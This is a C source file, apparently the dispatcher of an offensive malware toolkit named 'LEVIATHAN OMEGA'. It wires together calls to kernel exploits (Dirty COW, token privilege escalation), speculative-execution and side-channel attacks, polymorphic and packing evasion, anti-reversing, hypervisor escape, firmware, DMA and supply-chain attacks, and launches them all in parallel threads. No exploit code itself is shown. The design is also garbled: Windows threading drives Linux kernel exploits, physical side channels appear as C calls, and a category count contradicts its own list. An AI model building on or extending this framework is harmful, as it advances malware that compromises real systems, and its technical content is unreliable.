/*
 * LEVIATHAN OMEGA — ADVANCED MODULE DISPATCHER
 * Aggregates all advanced subsystems and exposes granular entry points.
 * Every advanced_run_* function launches its category in parallel threads;
 * advanced_run_all() fires the complete battery.
 *
 * 0% ChaCha20. 0% TOR. 0% SHA3. Pure C + pure math crypto.
 */

#include "../include/advanced.h"

/* ═══════ INTERNAL HELPERS ═══════ */

typedef void (*adv_thread_fn)(void);

static void advanced_spawn(adv_thread_fn fn) {
    HANDLE t = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)fn, NULL, 0, NULL);
    if (t) CloseHandle(t);
}

/* ═══════ CATEGORY DISPATCHERS ═══════ */

void advanced_run_kernel(void) {
    ke_dirty_cow();
    ke_modprobe_path();
    ke_core_pattern();
    ke_ret2dir();
    ke_physmap_spray();
}

void advanced_run_windows_kernel(void) {
    ke_win_hevd_stack_overflow();
    ke_win32k_ndx();
    ke_win_token_privilege_escalation();
    ke_win_registry_orphan();
    ke_win_driver_object_hijack();
}

void advanced_run_speculative(void) {
    spec_spectre_v1();
    spec_spectre_v2();
    spec_meltdown();
}

void advanced_run_side_channel(void) {
    ad_power_analysis();
    ad_em_analysis();
    ad_acoustic();
}

void advanced_run_cache(void) {
    ad_flush_reload();
    ad_prime_probe();
    ad_evict_time();
}

void advanced_run_race(void) {
    ad_toctou();
    ad_signal_handler();
    ad_double_fetch();
}

void advanced_run_windows_race(void) {
    ad_win_toctou();
    ad_win_double_fetch();
    ad_win_cig_bypass();
}

void advanced_run_polymorphic(void) {
    ad_nop_inserter();
    ad_mutation_engine();
    ad_block_swapper();
}

void advanced_run_packing(void) {
    ad_vm_packing();
    ad_upx();
    ad_custom_rle();
}

void advanced_run_obfuscation(void) {
    ad_string_encrypt();
    ad_opaque_predicates();
    ad_control_flow_flat();
}

void advanced_run_adv_crypto(void) {
    ad_zk_snark();
    ad_mpc();
    ad_fhe();
}

void advanced_run_anti_reversing(void) {
    ad_integrity_check();
    ad_breakpoint_detect();
    ad_timing_detect();
}

void advanced_run_ai_attacks(void) {
    ad_model_inversion();
    ad_membership_inference();
    ad_adversarial_examples();
}

void advanced_run_fuzzing(void) {
    ad_syscalls_fuzz();
    ad_mmap_fuzz();
    ad_ioctl_fuzz();
}

void advanced_run_windows_fuzzing(void) {
    ad_win_syscall_fuzz();
    ad_win_ioctl_fuzz();
    ad_win_registry_fuzz();
}

void advanced_run_blockchain(void) {
    ad_smart_contract();
    ad_flash_loan();
    ad_51_percent();
}

void advanced_run_hypervisor(void) {
    ad_vm_escape();
    ad_vmcs_manipulation();
    ad_nested_virt_detect();
    ad_ept_mangle();
}

void advanced_run_dma(void) {
    ad_pcie_dma_read();
    ad_thunderbolt_dma();
    ad_dma_shield_bypass();
}

void advanced_run_firmware(void) {
    ad_uefi_nvram();
    ad_smm_callout();
    ad_intel_me();
    ad_spi_flash();
}

void advanced_run_gpu(void) {
    ad_gpu_side_channel();
    ad_gpu_row_hammer();
    ad_gpu_memory_leak();
}

void advanced_run_network_attacks(void) {
    ad_quic_desync();
    ad_http3_smuggle();
    ad_dns_rebinding();
}

void advanced_run_supply_chain(void) {
    ad_npm_confusion();
    ad_ci_cd_poison();
    ad_typosquat();
}

/* ═══════ MASTER DISPATCH ═══════ */

void advanced_run_all(void) {
    /* Original 13 categories */
    advanced_run_kernel();
    advanced_run_windows_kernel();
    advanced_run_speculative();
    advanced_run_side_channel();
    advanced_run_cache();
    advanced_run_race();
    advanced_run_windows_race();
    advanced_run_polymorphic();
    advanced_run_packing();
    advanced_run_obfuscation();
    advanced_run_adv_crypto();
    advanced_run_anti_reversing();
    advanced_run_ai_attacks();
    advanced_run_fuzzing();
    advanced_run_windows_fuzzing();
    advanced_run_blockchain();
    /* New categories */
    advanced_run_hypervisor();
    advanced_run_dma();
    advanced_run_firmware();
    advanced_run_gpu();
    advanced_run_network_attacks();
    advanced_run_supply_chain();
}

/* ═══════ PARALLEL MASTER (threaded variant for bootstrap) ═══════ */

static adv_thread_fn advanced_fns[] = {
    advanced_run_kernel,
    advanced_run_windows_kernel,
    advanced_run_speculative,
    advanced_run_side_channel,
    advanced_run_cache,
    advanced_run_race,
    advanced_run_windows_race,
    advanced_run_polymorphic,
    advanced_run_packing,
    advanced_run_obfuscation,
    advanced_run_adv_crypto,
    advanced_run_anti_reversing,
    advanced_run_ai_attacks,
    advanced_run_fuzzing,
    advanced_run_windows_fuzzing,
    advanced_run_blockchain,
    advanced_run_hypervisor,
    advanced_run_dma,
    advanced_run_firmware,
    advanced_run_gpu,
    advanced_run_network_attacks,
    advanced_run_supply_chain,
    NULL
};

void advanced_run_all_parallel(void) {
    for (u32 i = 0; advanced_fns[i]; i++) {
        advanced_spawn(advanced_fns[i]);
    }
}
